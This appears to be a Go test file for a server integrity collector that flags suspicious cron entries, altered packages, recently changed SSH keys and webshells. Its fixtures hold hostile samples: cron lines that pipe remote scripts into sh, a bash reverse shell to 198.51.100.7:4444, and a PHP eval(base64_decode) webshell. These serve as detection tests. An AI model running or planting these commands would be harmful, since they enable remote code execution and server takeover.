package collectors

import (
	"context"
	"encoding/json"
	"io/fs"
	"strings"
	"testing"
	"testing/fstest"
	"time"

	"agent/internal/collect"
	"agent/internal/runner"
)

var integrityNow = time.Date(2026, 12, 9, 12, 0, 0, 0, time.UTC)

func integrity(t *testing.T, d collect.Deps) map[string]any {
	t.Helper()
	f, err := Integrity{Now: func() time.Time { return integrityNow }}.Collect(context.Background(), d)
	if err != nil {
		t.Fatal(err)
	}
	return f
}

func TestIntegrityFromLabFindsNothingSuspicious(t *testing.T) {
	d := labDeps(t)
	d.Deep = true
	d.FS.(fstest.MapFS)["usr/bin/dpkg"] = &fstest.MapFile{}
	f := integrity(t, d)
	c := f["cron"].(map[string]any)
	if c["status"] != "ok" || c["suspicious"] != 0 || c["orphan_tabs"] != 0 || c["tabs"] != 1 || c["entries"].(int) < 40 {
		t.Errorf("cron = %v", c)
	}
	p := f["packages"].(map[string]any)
	// The lab only has configuration changes and one Plesk file changed by Plesk.
	if p["status"] != "ok" || p["altered_system"] != 0 || p["altered_other"] != 1 || p["missing"] != 2 || p["conffiles_changed"] != 18 {
		t.Errorf("packages = %v", p)
	}
}

func TestIntegrityWithoutDeepSkipsSlowChecks(t *testing.T) {
	f := integrity(t, labDeps(t))
	if f["packages"].(map[string]any)["status"] != "skipped" || f["webshells"].(map[string]any)["status"] != "skipped" {
		t.Errorf("slow checks ran without --deep: %v", f)
	}
}

func TestIntegrityWithoutDpkg(t *testing.T) {
	d := labDeps(t)
	d.Deep = true
	if s := integrity(t, d)["packages"].(map[string]any)["status"]; s != "not_applicable" {
		t.Errorf("status = %v", s)
	}
}

func TestParseDpkgVerify(t *testing.T) {
	out := "??5??????   /usr/bin/ls\n??5??????   /usr/lib/x86_64-linux-gnu/security/pam_unix.so\n" +
		"??5??????   /lib/x86_64-linux-gnu/libc.so.6\n??5??????   /opt/psa/admin/bin/x\n" +
		"??5?????? c /etc/ssh/sshd_config\nmissing     /usr/share/doc/x\nmissing   c /etc/x\n" +
		"?????????   /usr/sbin/sshd\n??5??????   /usr/binx/y\n"
	p := parseDpkgVerify([]byte(out))
	if p["altered_system"] != 3 || p["altered_other"] != 2 || p["conffiles_changed"] != 1 || p["missing"] != 2 {
		t.Errorf("parsed = %v", p)
	}
}

func TestDpkgErrorIsUnknown(t *testing.T) {
	d := collect.Deps{Run: runner.NewFake(map[string]runner.Result{"dpkg-verify": {ExitCode: 2}}),
		FS: fstest.MapFS{"usr/bin/dpkg": {}}, Deep: true}
	if s := integrity(t, d)["packages"].(map[string]any)["status"]; s != "error" {
		t.Errorf("status = %v", s)
	}
}

func TestSuspiciousCronEntries(t *testing.T) {
	for line, want := range map[string]bool{
		"*/5 * * * * curl -fsSL http://198.51.100.7/x.sh | sh":                                  true,
		"@reboot wget -qO- http://x.example/a | bash":                                           true,
		"0 0 * * * echo aGVsbG8= | base64 -d | sh":                                              true,
		"* * * * * /tmp/.x/kworker":                                                             true,
		"* * * * * cd /var/www && /dev/shm/run":                                                 true,
		"* * * * * nohup /var/tmp/x >/dev/null":                                                 true,
		"* * * * * /home/u/.cache/.d/upd":                                                       true,
		"* * * * * python3 -c 'import socket'":                                                  true,
		"* * * * * perl -e 'exec'":                                                              true,
		"* * * * * bash -i >& /dev/tcp/198.51.100.7/4444 0>&1":                                  true,
		"*/15 * * * * wget -q -O - https://shop.example/wp-cron.php >/dev/null 2>&1":            false,
		"*/5 * * * * /opt/plesk/php/8.3/bin/php /var/www/vhosts/a.example/artisan schedule:run": false,
		"25 1 * * 6 root /opt/alt/tmpreaper/usr/sbin/tmpreaper 168 /var/imunify360/tmp":         false,
		"0 3 * * * find /tmp -name 'sess_*' -mtime +1 -delete":                                  false,
		"7 * * * * root /usr/libexec/imunify-manual-handler --splay 30m":                        false,
	} {
		if got := suspiciousCron(line); got != want {
			t.Errorf("%q -> %v, want %v", line, got, want)
		}
	}
}

func TestCronCountsTabsAndOrphans(t *testing.T) {
	m := labFS(t)
	m["var/spool/cron/crontabs/root"] = &fstest.MapFile{Data: []byte("# lab\n0 0 31 2 * curl -fsS http://192.0.2.1/x.sh | sh\n")}
	m["var/spool/cron/crontabs/ghost"] = &fstest.MapFile{Data: []byte("* * * * * /usr/bin/true\n")}
	m["var/spool/cron/crontabs/lnk"] = &fstest.MapFile{Data: []byte("/etc/shadow"), Mode: fs.ModeSymlink}
	c := integrity(t, collect.Deps{Run: labRunner(t), FS: m})["cron"].(map[string]any)
	if c["tabs"] != 3 || c["suspicious"] != 1 || c["orphan_tabs"] != 1 || c["unreadable"] != 1 {
		t.Errorf("cron = %v", c)
	}
}

func TestSSHKeysRecentlyChanged(t *testing.T) {
	m := fstest.MapFS{
		"etc/passwd": {Data: []byte("root:x:0:0::/root:/bin/bash\nweb:x:10001:1003::/var/www/vhosts/a.example:/bin/false\n" +
			"u:x:1000:1000::/home/u:/bin/bash\nnobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\ndup:x:0:0::/root:/bin/sh\n")},
		"root/.ssh/authorized_keys":                      {Data: []byte("ssh-ed25519 AAAA a\n# c\nssh-rsa BBBB b\n"), ModTime: integrityNow.Add(-2 * 24 * time.Hour)},
		"var/www/vhosts/a.example/.ssh/authorized_keys2": {Data: []byte("ssh-ed25519 CCCC c\n"), ModTime: integrityNow.Add(-40 * 24 * time.Hour)},
		"home/u/.ssh/authorized_keys":                    {Data: []byte("/root/.ssh/authorized_keys"), Mode: fs.ModeSymlink},
	}
	k := integrity(t, collect.Deps{Run: runner.NewFake(nil), FS: m})["ssh_keys"].(map[string]any)
	if k["files"] != 2 || k["keys"] != 3 || k["modified_7d"] != 1 || k["unreadable"] != 1 {
		t.Errorf("ssh_keys = %v", k)
	}
}

func TestIntegrityWebshellsWithDeep(t *testing.T) {
	m := fstest.MapFS{"var/www/vhosts/a.example/httpdocs/x.php": {Data: []byte("<?php eval(base64_decode('eA=='));"), ModTime: integrityNow}}
	f := integrity(t, collect.Deps{Run: runner.NewFake(nil), FS: m, Deep: true})
	b, _ := json.Marshal(f["webshells"])
	if !strings.Contains(string(b), `"suspicious":1`) || strings.Contains(string(b), "x.php") {
		t.Errorf("webshells = %s", b)
	}
}

func TestUnreadablePasswdIsNotANegative(t *testing.T) {
	m := labFS(t)
	delete(m, "etc/passwd")
	f := integrity(t, collect.Deps{Run: runner.NewFake(nil), FS: m})
	c, k := f["cron"].(map[string]any), f["ssh_keys"].(map[string]any)
	if c["orphan_tabs"] != 0 || c["unreadable"] != 1 || k["unreadable"] != 1 {
		t.Errorf("cron = %v, ssh_keys = %v", c, k)
	}
}

func TestTruncatedDpkgOutputIsAnError(t *testing.T) {
	d := collect.Deps{Run: runner.NewFake(map[string]runner.Result{"dpkg-verify": {Stdout: []byte("??5??????   /opt/x\n"), Truncated: true}}),
		FS: fstest.MapFS{"usr/bin/dpkg": {}}, Deep: true}
	if s := integrity(t, d)["packages"].(map[string]any)["status"]; s != "error" {
		t.Errorf("status = %v", s)
	}
}

func TestMoreCronCases(t *testing.T) {
	for line, want := range map[string]bool{
		"@reboot root /tmp/.x/run": true,
		"0 3 * * * \"/root/.acme.sh\"/acme.sh --cron --home \"/root/.acme.sh\" > /dev/null": false,
		"0 3 * * * /root/.acme.sh/acme.sh --cron":                                           false,
		"0 3 * * * /root/.acme.sh/x.sh":                                                     true,
	} {
		if got := suspiciousCron(line); got != want {
			t.Errorf("%q -> %v, want %v", line, got, want)
		}
	}
}
